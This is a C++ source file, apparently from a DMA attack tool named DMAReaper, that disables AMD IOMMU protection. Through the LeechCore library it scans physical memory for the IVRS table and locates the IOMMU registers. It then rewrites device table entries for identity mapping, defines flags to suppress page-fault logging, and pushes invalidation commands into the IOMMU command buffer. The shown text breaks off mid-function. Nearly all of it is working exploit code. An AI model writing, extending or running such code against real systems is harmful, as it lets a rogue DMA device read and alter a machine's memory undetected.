/**
 * @file DMAReaper.cpp
 * @brief DMAReaper Implementation - AMD IOMMU Bypass
 *
 * This module provides functionality to:
 * 1. Locate AMD IOMMU via IVRS ACPI table
 * 2. Auto-detect DMA device PCI bus number
 * 3. Configure identity-mapped page tables for DMA device
 */

#include "DMAReaper.h"
#include <cstdio>
#include <cstdarg>
#include <cstring>
#include <stdexcept>

//=============================================================================
// AMD IOMMU Constants (per AMD IOMMU Specification)
//=============================================================================
namespace {
    //-------------------------------------------------------------------------
    // DTE qword0 bits (Device Table Entry)
    //|  Bits | Field                       | Meaning (per spec)                                                                                                                                                              |
    //| ----: | -------------------------- - | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ - |
    //|    63 | **Reserved * *| Must be 0; non - zero reported as an event when * *V = 1 * *. ([AMD Documentation][1])                                                                                                 |
    //|    62 | **IW * *| I / O * *write * *permission(used with page - table perms; if Mode = 000b, this bit defines write permission). ([AMD Documentation][1])                                                |
    //|    61 | **IR * *| I / O * *read * *permission(used with page - table perms; if Mode = 000b, this bit defines read permission). ([AMD Documentation][1])                                                  |
    //| 60:58 | **GCR3 TRP[14:12] * *| Guest CR3 table root pointer upper bits(used when guest translation supported / enabled; otherwise must be 0). ([AMD Documentation][1])                                          |
    //| 57 : 56 | **GLX * *| Guest CR3 table * *levels * *(00 = 1 - level, 01 = 2 - level, 10 = 3 - level, 11 = reserved).Ignored when * *GV = 0 * *; must be 0 if** GTSup = 0 * *. ([AMD Documentation][1])                         |
    //|    55 | **GV * *| Guest translation valid : 0 = GPA→SPA only; 1 = guest translation active when PASID valid(uses GLX + GCR3 table root pointer).Must be 0 if** GTSup = 0 * *. ([AMD Documentation][1])   |
    //|    54 | **GIoV * *| Guest I / O protection valid(treat no - PASID as PASID = 0 when enabled; requires GIoSup, etc.). ([AMD Documentation][1])                                                            |
    //|    53 | **GPRP * *| Guest PPR auto - response includes PASID when request had PASID(requires EPHSup). ([AMD Documentation][1])                                                                       |
    //|    52 | **PPR * *| Enables PRI Page - Request(PPR) requests; if disabled, PPR requests dropped and logged. ([AMD Documentation][1])                                                                 |
    //| 51:12 | **Page Table Root Pointer * *| System physical address of the * *root page table * *for the device’s** GPA→SPA** translation; used only when translation enabled. ([AMD Documentation][1])                       |
    //|  11:9 | **Mode * *| GPA→SPA paging depth : **000b disabled * *(SPA = GPA; access via IR / IW), ** 001b..110b = 1..6 levels**, **111b reserved * *(and can be event when V = 1, TV = 1). ([AMD Documentation][1]) |
    //|   8 : 7 | **HAD * *| Host Access / Dirty update control(whether IOMMU sets Access / Dirty bits in host tables; depends on HASup / HDSup). ([AMD Documentation][1])                                        |
    //|   6 : 2 | **Reserved * *| Non - zero reported as an event when * *V = 1 * *. ([AMD Documentation][1])                                                                                                            |
    //|     1 | **TV * *| Translation info valid(covers IW / IR, root pointer, Mode, GV).Not meaningful when V = 0. ([AMD Documentation][1])                                                                |
    //|     0 | **V * *| DTE valid(when 0, DTE bits[127:1] invalid; transactions not intercepted by interrupt remap are passed through). ([AMD Documentation][1]) |
    //[1] : https ://docs.amd.com/api/khub/documents/GD6kOXjzWsek8QUbn_qMvg/content "AMD I/O Virtualization Technology (IOMMU) Specification, 48882"
    //-------------------------------------------------------------------------
    constexpr uint64_t DTE_V  = (1ULL << 0);             // bit 0:  Valid
    constexpr uint64_t DTE_TV = (1ULL << 1);             // bit 1:  Translation Valid
    // bits [8:5]: reserved in DTE (used for NextLevel in PTE)
    // bits [11:9]: Mode (0=passthrough, 4=4-level paging)
    constexpr uint64_t DTE_MODE_SHIFT = 9;
    constexpr uint64_t DTE_MODE_4LEVEL = (4ULL << DTE_MODE_SHIFT);
    // bits [51:12]: Page Table Root pointer (4KB aligned)
    constexpr uint64_t DTE_IR = (1ULL << 61);            // bit 61: IO Read permission
    constexpr uint64_t DTE_IW = (1ULL << 62);            // bit 62: IO Write permission

    //-------------------------------------------------------------------------
    // DTE qword1 (bits 127:64) — translation/ATS + domain fields
    //-------------------------------------------------------------------------
    //| Bits | Field | What it controls                                                                                                                                                                         |
    //| ------: | ---------------------------------- - | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
    //| 127 : 107 | **GCR3 Table Root Pointer[51:31] * *| Guest CR3 table root pointer upper bits(used when guest translation active).                                                                                                            |
    //|     106 | **SATS * *| Secure ATS(ATS requests processed as secure vs non - secure).                                                                                                                             |
    //| 105 : 104 | **SysMgt * *| Handling of device - initiated accesses in the * system management address space * (block / forward / translate modes).                                                                          |
    //|     103 | **EX * *| “Allow exclusion”(whether accesses to the IOMMU exclusion range bypass translation / access checks).                                                                                      |
    //|     102 | **SD * *| Snoop - disable for IOMMU page - table walks for this device.                                                                                                                                |
    //|     101 | **Cache * *| IOTLB cache hint for ATS translations(cache vs avoid caching).                                                                                                                          |
    //|  100 : 99 | **IoCtl * *| Port I / O control(block / forward / translate - as - memory / reserved).                                                                                                                           |
    //|      98 | **SA * *| Suppress * all * IO_PAGE_FAULT event logging for memory accesses from this device.                                                                                                         |
    //|      97 | **SE * *| Suppress repeated IO_PAGE_FAULT logs(only first fault while cached).                                                                                                                    |
    //|      96 | **I * *| ATS / IOTLB enable(controls response to ATS translation requests).                                                                                                                        |
    //|   95 : 80 | **GCR3 Table Root Pointer[30:15] * *| Guest CR3 table root pointer lower bits(when guest translation supported / enabled).                                                                                                      |
    //|   79 : 64 | **DomainID * *| Software - chosen domain tag used by the IOMMU to tag translation caches + event log entries; devices sharing a DomainID must share Mode / root pointer settings(or behavior is undefined). |

    // bits [15:0] (DTE[79:64]): Domain ID
    // bit 16 (DTE[80]): I (IOTLB enable)
    // bit 17 (DTE[81]): SE (Suppress I/O page fault events)
    constexpr uint64_t DTE_DOMID_SHIFT = 0;
    constexpr uint64_t DTE_I  = (1ULL << 16);            // IOTLB enable
    constexpr uint64_t DTE_SE = (1ULL << 17);            // Suppress page fault events

    //-------------------------------------------------------------------------
    // DTE qword2 (bits 191:128) — interrupt remapping controls + interrupt table pointer
    //-------------------------------------------------------------------------
    //| Bits | Field | What it controls                                                                                                                                                         |
    //| ------: | -------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
    //|     191 | **Lint1Pass * *| Pass - through vs target - abort for LINT1(legacy PIC NMI) interrupt messages.                                                                                              |
    //|     190 | **Lint0Pass * *| Pass - through vs target - abort for LINT0(legacy PIC ExtInt) interrupt messages.                                                                                           |
    //| 189 : 188 | **IntCtl * *| Fixed / arbitrated interrupt handling : abort / forward unmapped / remap / reserved.If * *IntCtl = 10b**, interrupt - table root pointer must be valid; otherwise it’s ignored. |
    //|     187 | **HPTMode * *| Host Page Table Mode hint(optimization hint; reserved if SATSSup = 0).                                                                                                    |
    //|     186 | **NMIPass * *| Pass - through vs target - abort for NMI messages.                                                                                                                           |
    //|     185 | **EIntPass * *| Pass - through vs target - abort for ExtInt messages.                                                                                                                        |
    //|     184 | **InitPass * *| Pass - through vs target - abort for INIT messages.                                                                                                                          |
    //| 183:182 | **GuestPagingMode * *| Guest page - table start level when guest translation enabled(Start Level 4 = PML4E, 5 = PML5E; others reserved).                                                             |
    //| 181 : 180 | **Reserved * *| Must be 0.                                                                                                                                                               |
    //| 179 : 134 | **Interrupt Table Root Pointer * *| SPA base of the device’s interrupt remapping table(only used when interrupt translation enabled); must be** 128 - byte aligned * *.                                         |
    //|     133 | **IG * *| Ignore unmapped interrupts(suppresses IO_PAGE_FAULT event logging for interrupt messages).                                                                              |
    //| 132:129 | **IntTabLen * *| Interrupt table length encoding(1 entry … up to 2048 entries; 11xxb reserved).                                                                                          |
    //|     128 | **IV * *| Interrupt map valid(enables use of the interrupt - remapping portion). |

    //-------------------------------------------------------------------------
    // DTE qword3 (bits 255:192) — vIOMMU + guest IDs + attribute override
    //-------------------------------------------------------------------------
    //| Bits | Field | What it controls                                                                                          |
    //| ------:     | ------------------ - | -------------------------------------------------------------------------------------------------------- - |
    //| 255 : 248   | **SnoopAttribute * *| Used(when AttrV = 1) with guest PTE bits to help set the ATS “N / NoSnoop” behavior for guest ATS responses. |
    //|     247     | **Mode0FC * *| FC override used when DTE.Mode = 0 for untranslated DMA + guest ATS requests(affects NoSnoop handling).    |
    //|     246     | **AttrV * *| Attribute override valid for Mode0FC / SnoopAttribute(otherwise those fields must be 0).                   |
    //|     245     | **Reserved * *| Must be 0 (reserved check behavior differs when SNPSup = 1).                                                |
    //| 244 : 240   | **Reserved * *| Must be 0.                                                                                                |
    //| 239 : 224   | **GuestID[15:0] * *| Host - assigned guest identifier(meaningful only when vIOMMU is enabled for the device).                   |
    //| 223 : 208   | **GDeviceID[15:0] * *| Guest - assigned DeviceID for the device(can differ from host DeviceID).                                   |
    //|     207     | **vImuEn * *| Device is assigned under a guest with IOMMU virtualization enabled(vIOMMU).                              |
    //| 206 : 192   | **Reserved * *| Must be 0 (non - zero may be reported as an event when IV = 1 per the table text). |


    //-------------------------------------------------------------------------
    // Page Table Entry bits (per AMD IOMMU Specification)
    //
    // PTE format (bits [63:0]):
    //   [62]    IW - IO Write permission
    //   [61]    IR - IO Read permission
    //   [51:12] Page Address (SPA of mapped page, or next-level table)
    //   [8:5]   NextLevel - next translation level (or 7 for large page)
    //   [0]     PR - Present/Valid
    //
    // For large pages, NextLevel=7 and page size is determined by
    // physical address alignment (first zero bit starting at bit 12)
    //-------------------------------------------------------------------------
    constexpr uint64_t IOMMU_PR = (1ULL << 0);           // Present/Valid
    constexpr uint64_t IOMMU_IR = (1ULL << 61);          // IO Read permission
    constexpr uint64_t IOMMU_IW = (1ULL << 62);          // IO Write permission

    // NextLevel=7 indicates large page terminal entry
    // Page size derived from physical address alignment:
    //   - 2MB aligned (bits [20:12]=0) → 2MB page
    //   - 1GB aligned (bits [29:12]=0) → 1GB page
    constexpr uint64_t IOMMU_LARGE_PAGE = (7ULL << 5);   // NextLevel=7 for large pages (0xE0)

    // NextLevel field values (bits [8:5]) - for non-leaf PTE entries
    constexpr uint64_t NEXT_LEVEL_PDPT = (3ULL << 5);    // Points to PDPT (level 3)
    constexpr uint64_t NEXT_LEVEL_PD   = (2ULL << 5);    // Points to PD (level 2)

    // Combined permission bits for read+write access
    constexpr uint64_t IOMMU_RW = IOMMU_IR | IOMMU_IW;

    //-------------------------------------------------------------------------
    // Address masks
    //-------------------------------------------------------------------------
    constexpr uint64_t ADDR_MASK_4K  = 0x000FFFFFFFFFF000ULL;  // 4KB aligned
    constexpr uint64_t ADDR_MASK_2M  = 0x000FFFFFFFE00000ULL;  // 2MB aligned

    // Page table location offset from Device Table Base
    // BIOS typically reserves 2MB for IOMMU structures
    // Device Table is at base, page tables placed at +1MB offset
    // This keeps page tables within the 2MB reserved region, safe from OS allocation
    constexpr uint64_t PAGE_TABLE_OFFSET = 0x100000;  // 1MB offset
    constexpr uint64_t RESERVED_REGION_SIZE = 0x200000;  // 2MB reserved region
}

//=============================================================================
// Constructor / Destructor
//=============================================================================

DMAReaper::DMAReaper() = default;

DMAReaper::~DMAReaper() {
    Close();
}

//=============================================================================
// Initialization
//=============================================================================

bool DMAReaper::Initialize(const char* device, const char* remote) {
    LC_CONFIG config = { 0 };
    config.dwVersion = LC_CONFIG_VERSION;
    config.dwPrintfVerbosity = m_config.verbose ? LC_CONFIG_PRINTF_V : 0;

    // Determine connection type
    bool isRemoteDevice = (strncmp(device, "rpc://", 6) == 0) ||
                          (strncmp(device, "rawudp://", 9) == 0);

    if (remote && remote[0] != '\0') {
        strncpy_s(config.szRemote, remote, MAX_PATH - 1);
        strncpy_s(config.szDevice, device, MAX_PATH - 1);
        LogVerbose("[*] Connecting to remote: %s (device: %s)\n", remote, device);
    } else if (isRemoteDevice) {
        strncpy_s(config.szDevice, device, MAX_PATH - 1);
        LogVerbose("[*] Connecting to: %s\n", device);
    } else {
        strncpy_s(config.szDevice, device, MAX_PATH - 1);
        LogVerbose("[*] Initializing local device: %s\n", device);
    }

    // Create LeechCore handle
    PLC_CONFIG_ERRORINFO pErrorInfo = nullptr;
    m_hLC = LcCreateEx(&config, &pErrorInfo);

    if (!m_hLC) {
        LogUI("[-] 无法初始化设备\n");
        if (pErrorInfo) {
            if (pErrorInfo->cwszUserText > 0) {
                LogVerbose("[-] Error: %S\n", pErrorInfo->wszUserText);
            }
            LcMemFree(pErrorInfo);
        }
        return false;
    }

    if (pErrorInfo) {
        LcMemFree(pErrorInfo);
    }

    LogUI("[+] 设备已连接\n");
    LogVerbose("[+] LeechCore device initialized: %s\n", config.szDeviceName);
    return true;
}

void DMAReaper::Close() {
    if (m_hLC) {
        LcClose(m_hLC);
        m_hLC = nullptr;
    }
}

//=============================================================================
// Logging
//=============================================================================

void DMAReaper::Log(LogLevel level, const char* fmt, ...) {
    char buffer[2048];
    va_list args;
    va_start(args, fmt);
    vsnprintf(buffer, sizeof(buffer), fmt, args);
    va_end(args);

    if (m_logCallback) {
        m_logCallback(level, buffer, m_logUserData);
    }
}

void DMAReaper::LogUI(const char* fmt, ...) {
    char buffer[2048];
    va_list args;
    va_start(args, fmt);
    vsnprintf(buffer, sizeof(buffer), fmt, args);
    va_end(args);

    if (m_logCallback) {
        m_logCallback(LogLevel::UI, buffer, m_logUserData);
    }
}

void DMAReaper::LogVerbose(const char* fmt, ...) {
    char buffer[2048];
    va_list args;
    va_start(args, fmt);
    vsnprintf(buffer, sizeof(buffer), fmt, args);
    va_end(args);

    if (m_logCallback) {
        m_logCallback(LogLevel::Verbose, buffer, m_logUserData);
    }
}

//=============================================================================
// Memory Access (Low-level DMA operations)
//=============================================================================

bool DMAReaper::ReadBytes(uint64_t addr, size_t size, uint8_t* buffer) {
    if (!m_hLC || !buffer) return false;
    return LcRead(m_hLC, addr, (DWORD)size, buffer) != 0;
}

bool DMAReaper::WriteBytes(uint64_t addr, size_t size, const uint8_t* buffer) {
    if (!m_hLC || !buffer) return false;
    return LcWrite(m_hLC, addr, (DWORD)size, (PBYTE)buffer) != 0;
}

uint64_t DMAReaper::ReadU64(uint64_t addr) {
    uint64_t value = 0;
    if (!ReadBytes(addr, sizeof(value), (uint8_t*)&value)) {
        throw std::runtime_error("Failed to read U64");
    }
    return value;
}

uint32_t DMAReaper::ReadU32(uint64_t addr) {
    uint32_t value = 0;
    if (!ReadBytes(addr, sizeof(value), (uint8_t*)&value)) {
        throw std::runtime_error("Failed to read U32");
    }
    return value;
}

bool DMAReaper::WriteU64(uint64_t addr, uint64_t value) {
    return WriteBytes(addr, sizeof(uint64_t), (const uint8_t*)&value);
}

bool DMAReaper::WriteU32(uint64_t addr, uint32_t value) {
    return WriteBytes(addr, sizeof(uint32_t), (const uint8_t*)&value);
}

//=============================================================================
// ACPI Table Search
//=============================================================================

uint64_t DMAReaper::FindAcpiVendorTable(uint64_t efiSystemTableAddr) {
    uint8_t efiData[0x80];
    if (!ReadBytes(efiSystemTableAddr, sizeof(efiData), efiData)) {
        return 0;
    }

    uint64_t numTableEntries = *(uint64_t*)(efiData + 0x68);
    uint64_t configTablePtr = *(uint64_t*)(efiData + 0x70);

    if (numTableEntries == 0 || numTableEntries > 100 || configTablePtr == 0) {
        return 0;
    }

    for (uint64_t i = 0; i < numTableEntries; i++) {
        EFI_CONFIGURATION_TABLE entry;
        if (!ReadBytes(configTablePtr + i * sizeof(entry), sizeof(entry), (uint8_t*)&entry)) {
            continue;
        }

        if (memcmp(entry.VendorGuid, ACPI20_GUID, sizeof(ACPI20_GUID)) == 0) {
            return entry.VendorTable;
        }
    }
    return 0;
}

uint64_t DMAReaper::FindIvrsFromRsdp(uint64_t rsdpAddr) {
    ACPI_RSDP rsdp;
    if (!ReadBytes(rsdpAddr, sizeof(rsdp), (uint8_t*)&rsdp)) {
        return 0;
    }

    uint64_t xsdtAddr = (rsdp.Revision >= 2) ? rsdp.XsdtAddress : rsdp.RsdtAddress;
    if (xsdtAddr == 0) return 0;

    ACPI_TABLE_HEADER xsdtHeader;
    if (!ReadBytes(xsdtAddr, sizeof(xsdtHeader), (uint8_t*)&xsdtHeader)) {
        return 0;
    }

    size_t entrySize = (rsdp.Revision >= 2) ? 8 : 4;
    size_t numEntries = (xsdtHeader.Length - sizeof(ACPI_TABLE_HEADER)) / entrySize;

    for (size_t i = 0; i < numEntries; i++) {
        uint64_t tableAddr = 0;
        uint64_t entryAddr = xsdtAddr + sizeof(ACPI_TABLE_HEADER) + i * entrySize;

        if (entrySize == 8) {
            if (!ReadBytes(entryAddr, 8, (uint8_t*)&tableAddr)) continue;
        } else {
            uint32_t addr32 = 0;
            if (!ReadBytes(entryAddr, 4, (uint8_t*)&addr32)) continue;
            tableAddr = addr32;
        }

        if (tableAddr == 0) continue;

        char sig[5] = {0};
        if (!ReadBytes(tableAddr, 4, (uint8_t*)sig)) continue;

        if (memcmp(sig, "IVRS", 4) == 0) {
            return tableAddr;
        }
    }
    return 0;
}

uint64_t DMAReaper::ScanForIvrsTable(int maxAttempts) {
    LogVerbose("[*] Scanning memory for IVRS table...\n");
    m_seenCandidates.clear();

    uint64_t totalRange = m_config.maxAddr - m_config.minAddr;
    uint64_t lastProgressMB = 0;

    for (uint64_t baseAddr = m_config.minAddr; baseAddr < m_config.maxAddr; baseAddr += PAGE_SIZE * BATCH_SIZE) {
        // Log progress every 256MB
        uint64_t currentMB = (baseAddr - m_config.minAddr) / (1024 * 1024);
        if (currentMB >= lastProgressMB + 256) {
            lastProgressMB = currentMB;
            LogUI("[*] 扫描中: %llu MB / %llu MB\n", currentMB, totalRange / (1024 * 1024));
        }

        std::vector<uint64_t> batchAddrs;
        for (uint32_t i = 0; i < BATCH_SIZE; i++) {
            uint64_t addr = baseAddr + i * PAGE_SIZE;
            if (addr < m_config.maxAddr) {
                batchAddrs.push_back(addr);
            }
        }
        if (batchAddrs.empty()) break;

        for (int attempt = 0; attempt < maxAttempts; attempt++) {
            PPMEM_SCATTER ppMEMs = nullptr;
            if (!LcAllocScatter1((DWORD)batchAddrs.size(), &ppMEMs)) continue;

            for (size_t i = 0; i < batchAddrs.size(); i++) {
                ppMEMs[i]->qwA = batchAddrs[i];
            }

            LcReadScatter(m_hLC, (DWORD)batchAddrs.size(), ppMEMs);

            for (size_t i = 0; i < batchAddrs.size(); i++) {
                if (!ppMEMs[i]->f || ppMEMs[i]->cb < 8) continue;

                uint64_t addr = ppMEMs[i]->qwA;
                uint8_t* data = ppMEMs[i]->pb;
                DWORD dataLen = ppMEMs[i]->cb;

                for (DWORD offset = 0; offset + 8 <= dataLen; offset++) {
                    if (offset + 4 <= dataLen && memcmp(data + offset, "IVRS", 4) == 0) {
                        uint64_t absAddr = addr + offset;
                        if (m_seenCandidates.count(absAddr) == 0) {
                            m_seenCandidates.insert(absAddr);
                            if (offset + sizeof(ACPI_TABLE_HEADER) <= dataLen) {
                                ACPI_TABLE_HEADER* hdr = (ACPI_TABLE_HEADER*)(data + offset);
                                if (hdr->Length >= sizeof(ACPI_TABLE_HEADER) && hdr->Length < 0x10000) {
                                    LcMemFree(ppMEMs);
                                    return absAddr;
                                }
                            }
                        }
                    }
                }
            }
            LcMemFree(ppMEMs);
        }
    }
    return 0;
}

//=============================================================================
// IOMMU Discovery
//=============================================================================

uint64_t DMAReaper::FindIommuMmioBase() {
    LogUI("[*] 正在扫描...\n");
    LogVerbose("[*] Searching for IVRS table to locate IOMMU MMIO base...\n");

    // Scan memory for IVRS table
    uint64_t ivrsAddr = ScanForIvrsTable(m_config.intensity);
    if (ivrsAddr == 0) {
        LogUI("[-] 未找到配置表\n");
        LogVerbose("[-] Failed to find IVRS table\n");
        return 0;
    }

    // Verify signature
    uint8_t sig[4];
    if (!ReadBytes(ivrsAddr, 4, sig) || memcmp(sig, "IVRS", 4) != 0) {
        LogVerbose("[-] Found table is not IVRS\n");
        return 0;
    }

    // Read IVRS header
    IVRS_HEADER ivrsHeader;
    if (!ReadBytes(ivrsAddr, sizeof(ivrsHeader), (uint8_t*)&ivrsHeader)) {
        LogVerbose("[-] Failed to read IVRS header\n");
        return 0;
    }

    LogVerbose("[+] IVRS table found at: 0x%016llX (Length: %u)\n", ivrsAddr, ivrsHeader.Header.Length);

    // Read full table and parse IVHD blocks
    std::vector<uint8_t> tableData(ivrsHeader.Header.Length);
    if (!ReadBytes(ivrsAddr, ivrsHeader.Header.Length, tableData.data())) {
        LogVerbose("[-] Failed to read full IVRS table\n");
        return 0;
    }

    // Find first IVHD block (contains IOMMU MMIO base)
    size_t offset = sizeof(IVRS_HEADER);
    while (offset < ivrsHeader.Header.Length) {
        uint8_t blockType = tableData[offset];
        uint16_t blockLength = *(uint16_t*)(tableData.data() + offset + 2);
        if (blockLength == 0) break;

        // IVHD block types: 0x10 (legacy), 0x11, 0x40 (extended)
        if (blockType == 0x10 || blockType == 0x11 || blockType == 0x40) {
            if (offset + 16 <= ivrsHeader.Header.Length) {
                uint64_t mmioBase = *(uint64_t*)(tableData.data() + offset + 8);
                LogUI("[+] 找到配置\n");
                LogVerbose("[+] Found IOMMU MMIO Base: 0x%016llX\n", mmioBase);
                return mmioBase;
            }
        }
        offset += blockLength;
    }

    LogUI("[-] 未配置\n");
    LogVerbose("[-] No IVHD block found in IVRS table\n");
    return 0;
}

uint64_t DMAReaper::GetDeviceTableBase(uint64_t mmioBase) {
    uint32_t devTableBaseLow = ReadU32(mmioBase + AMD_IOMMU_MMIO::DEV_TABLE_BASE_LOW);
    uint32_t devTableBaseHigh = ReadU32(mmioBase + AMD_IOMMU_MMIO::DEV_TABLE_BASE_HIGH);
    uint64_t devTableBase = ((uint64_t)devTableBaseHigh << 32) | devTableBaseLow;
    return devTableBase & 0xFFFFFFFFFFFFF000ULL;
}

uint64_t DMAReaper::GetDeviceTableSize(uint64_t mmioBase) {
    // Per AMD IOMMU spec, bits [8:0] of DEV_TABLE_BASE_LOW contain the size field
    // Size = 2^(n+12) bytes, where n = bits[8:0]
    // n=0: 4KB (128 devices), n=9: 2MB (65536 devices - maximum)
    uint32_t devTableBaseLow = ReadU32(mmioBase + AMD_IOMMU_MMIO::DEV_TABLE_BASE_LOW);
    uint32_t sizeField = devTableBaseLow & 0x1FF;  // bits [8:0]
    uint64_t size = 1ULL << (sizeField + 12);      // 2^(n+12) bytes
    return size;
}

//=============================================================================
// Device Table Entry Operations
//=============================================================================

bool DMAReaper::ReadDeviceTableEntry(uint64_t deviceTableBase, uint16_t deviceId, AMD_DEVICE_TABLE_ENTRY& dte) {
    uint64_t dteAddr = deviceTableBase + (deviceId * sizeof(AMD_DEVICE_TABLE_ENTRY));
    return ReadBytes(dteAddr, sizeof(AMD_DEVICE_TABLE_ENTRY), (uint8_t*)&dte);
}

bool DMAReaper::WriteDeviceTableEntry(uint64_t deviceTableBase, uint16_t deviceId, const AMD_DEVICE_TABLE_ENTRY& dte) {
    uint64_t dteAddr = deviceTableBase + (deviceId * sizeof(AMD_DEVICE_TABLE_ENTRY));
    return WriteBytes(dteAddr, sizeof(AMD_DEVICE_TABLE_ENTRY), (const uint8_t*)&dte);
}

bool DMAReaper::InvalidateDeviceTableEntry(uint64_t mmioBase, uint16_t deviceId, bool poll) {
    // Issue INVALIDATE_DEVTAB_ENTRY command to force IOMMU to re-read DTE from memory
    // This is necessary because IOMMU may cache DTE entries
    //
    // Per AMD IOMMU Spec, INVALIDATE_DEVTAB_ENTRY command format (16 bytes / 128 bits):
    //   Dword +00: bits [15:0] = DeviceID, rest reserved
    //   Dword +04: bits [31:28] = Command type (0x02), rest reserved
    //   Dword +08: reserved
    //   Dword +0C: reserved

    LogVerbose("[*] Issuing INVALIDATE_DEVTAB_ENTRY for DeviceID 0x%04X...\n", deviceId);

    // Read Command Buffer Base Address Register (MMIO offset 0x0008, 64-bit)
    // Per spec: bits [51:12] = ComBase (4KB aligned), bits [59:56] = ComLen
    uint64_t cmdBufReg = ReadU64(mmioBase + AMD_IOMMU_MMIO::CMD_BUF_BASE_LOW);
    uint64_t cmdBufBase = cmdBufReg & 0x000FFFFFFFFFF000ULL;  // bits [51:12]
    uint32_t comLen = (uint32_t)((cmdBufReg >> 56) & 0x0F);   // bits [59:56]

    // Validate ComLen: per spec, values 0-7 are reserved, valid range is 8-15
    // ComLen=8 -> 256 entries (4KB), ComLen=15 -> 32768 entries (512KB)
    if (comLen < 8) {
        LogVerbose("[-] Invalid ComLen=%u (reserved value, must be 8-15)\n", comLen);
        return false;
    }

    // Entry count = 2^ComLen, each entry is 16 bytes
    uint64_t entryCount = 1ULL << comLen;
    uint64_t cmdBufLen = entryCount * 16;  // bytes

    LogVerbose("    Command Buffer Base: 0x%016llX, ComLen=%u, Entries=%llu, Size=0x%llX bytes\n",
               cmdBufBase, comLen, entryCount, cmdBufLen);

    if (cmdBufBase == 0) {
        LogVerbose("[-] Command buffer not configured\n");
        return false;
    }

    // Read current head and tail pointers
    // Bits [18:4] contain offset from base (16-byte aligned)
    uint64_t headReg = ReadU64(mmioBase + AMD_IOMMU_MMIO::CMD_BUF_HEAD);
    uint64_t tailReg = ReadU64(mmioBase + AMD_IOMMU_MMIO::CMD_BUF_TAIL);
    uint64_t headOffset = headReg & 0x7FFF0ULL;
    uint64_t tailOffset = tailReg & 0x7FFF0ULL;

    LogVerbose("    Head Offset: 0x%llX, Tail Offset: 0x%llX\n", headOffset, tailOffset);

    // Validate head/tail offsets are within buffer bounds
    // Per spec: if head/tail is outside ComLen range, behavior is undefined
    if (headOffset >= cmdBufLen || tailOffset >= cmdBufLen) {
        LogVerbose("[-] Invalid head/tail offset (outside buffer bounds)\n");
        return false;
    }

    // Calculate new tail after adding command
    uint64_t newTailOffset = tailOffset + 16;
    if (newTailOffset >= cmdBufLen) {
        newTailOffset = 0;  // Wrap around
    }

    // Check for buffer overrun: new tail must not equal head (would mean buffer full)
    // Per spec: advancing tail equal to or beyond head -> undefined behavior
    if (newTailOffset == headOffset) {
        LogVerbose("[-] Command buffer full, cannot add command\n");
        return false;
    }

    // Build INVALIDATE_DEVTAB_ENTRY command (16 bytes)
    // Dword +00: bits [15:0] = DeviceID
    // Dword +04: bits [31:28] = opcode (0x02)
    uint32_t cmd0 = (uint32_t)deviceId;          // +00: DeviceID in bits [15:0]
    uint32_t cmd1 = (0x02u << 28);               // +04: opcode in bits [31:28]
    uint32_t cmd2 = 0;                           // +08: reserved
    uint32_t cmd3 = 0;                           // +0C: reserved

    // Write command at current tail position (in system memory via DMA)
    uint64_t cmdAddr = cmdBufBase + tailOffset;
    if (!WriteU32(cmdAddr + 0, cmd0) ||
        !WriteU32(cmdAddr + 4, cmd1) ||
        !WriteU32(cmdAddr + 8, cmd2) ||
        !WriteU32(cmdAddr + 12, cmd3)) {
        LogVerbose("[-] Failed to write command at 0x%016llX\n", cmdAddr);
        return false;
    }

    LogVerbose("    Command written at: 0x%016llX (cmd0=0x%08X, cmd1=0x%08X)\n", cmdAddr, cmd0, cmd1);

    // Memory barrier: ensure command buffer writes are globally visible before tail update
    // DMA writes are serialized through LeechCore, but add explicit barrier for correctness
    MemoryBarrier();

    // Update tail pointer (MMIO write) to signal IOMMU to process the command
    uint64_t newTailReg = newTailOffset & 0x7FFF0ULL;
    if (!WriteU64(mmioBase + AMD_IOMMU_MMIO::CMD_BUF_TAIL, newTailReg)) {
        LogVerbose("[-] Failed to update tail pointer\n");
        return false;
    }

    LogVerbose("    New Tail Offset: 0x%llX\n", newTailOffset);

    if (!poll) {
        LogVerbose("    Fire-and-forget mode (no poll)\n");
        return true;
    }

    // Wait for command to be fetched by polling head pointer
    // Note: head==tail means command was fetched/validated, not necessarily fully executed
    // For guaranteed completion semantics, should use COMPLETION_WAIT command
    int timeout = 100;  // 100ms max wait
    while (timeout > 0) {
        headReg = ReadU64(mmioBase + AMD_IOMMU_MMIO::CMD_BUF_HEAD);
        headOffset = headReg & 0x7FFF0ULL;

        if (headOffset == newTailOffset) {
            LogVerbose("[+] Command fetched (head=tail=0x%llX)\n", headOffset);
            return true;
        }

        Sleep(1);
        timeout--;
    }

    LogVerbose("[!] Timeout waiting for command fetch\n");
    return true;  // Command was submitted
}

bool DMAReaper::InvalidateIotlbPages(uint64_t mmioBase, uint16_t domainId, bool poll) {
    // Issue INVALIDATE_IOMMU_PAGES command (03h) to flush IOTLB for a domain
    //
    // Per AMD IOMMU Spec (48882), Figure 46 / Table 36:
    //   Dword +00: bits [31:12] = PASID[19:0] (must be 0 when GN=0)
    //   Dword +04: bits [31:28] = Opcode (0x03), bits [15:0] = DomainID
    //   Dword +08: bits [31:12] = Address[31:12], bit [2] = GN, bit [1] = PDE, bit [0] = S
    //   Dword +0C: bits [31:0]  = Address[63:32]
    //
    // "Invalidate entire domain" pattern: S=1, PDE=1, GN=0, Address[63:12]=all 1s

    LogVerbose("[*] Issuing INVALIDATE_IOMMU_PAGES for DomainID 0x%04X...\n", domainId);

    // Read Command Buffer Base Address Register
    uint64_t cmdBufReg = ReadU64(mmioBase + AMD_IOMMU_MMIO::CMD_BUF_BASE_LOW);
    uint64_t cmdBufBase = cmdBufReg & 0x000FFFFFFFFFF000ULL;
    uint32_t comLen = (uint32_t)((cmdBufReg >> 56) & 0x0F);

    if (comLen < 8 || cmdBufBase == 0) {
        LogVerbose("[-] Command buffer not configured properly\n");
        return false;
    }

    uint64_t entryCount = 1ULL << comLen;
    uint64_t cmdBufLen = entryCount * 16;

    // Read current head and tail pointers
    uint64_t headReg = ReadU64(mmioBase + AMD_IOMMU_MMIO::CMD_BUF_HEAD);
    uint64_t tailReg = ReadU64(mmioBase + AMD_IOMMU_MMIO::CMD_BUF_TAIL);
    uint64_t headOffset = headReg & 0x7FFF0ULL;
    uint64_t tailOffset = tailReg & 0x7FFF0ULL;

    if (headOffset >= cmdBufLen || tailOffset >= cmdBufLen) {
        LogVerbose("[-] Invalid head/tail offset\n");
        return false;
    }

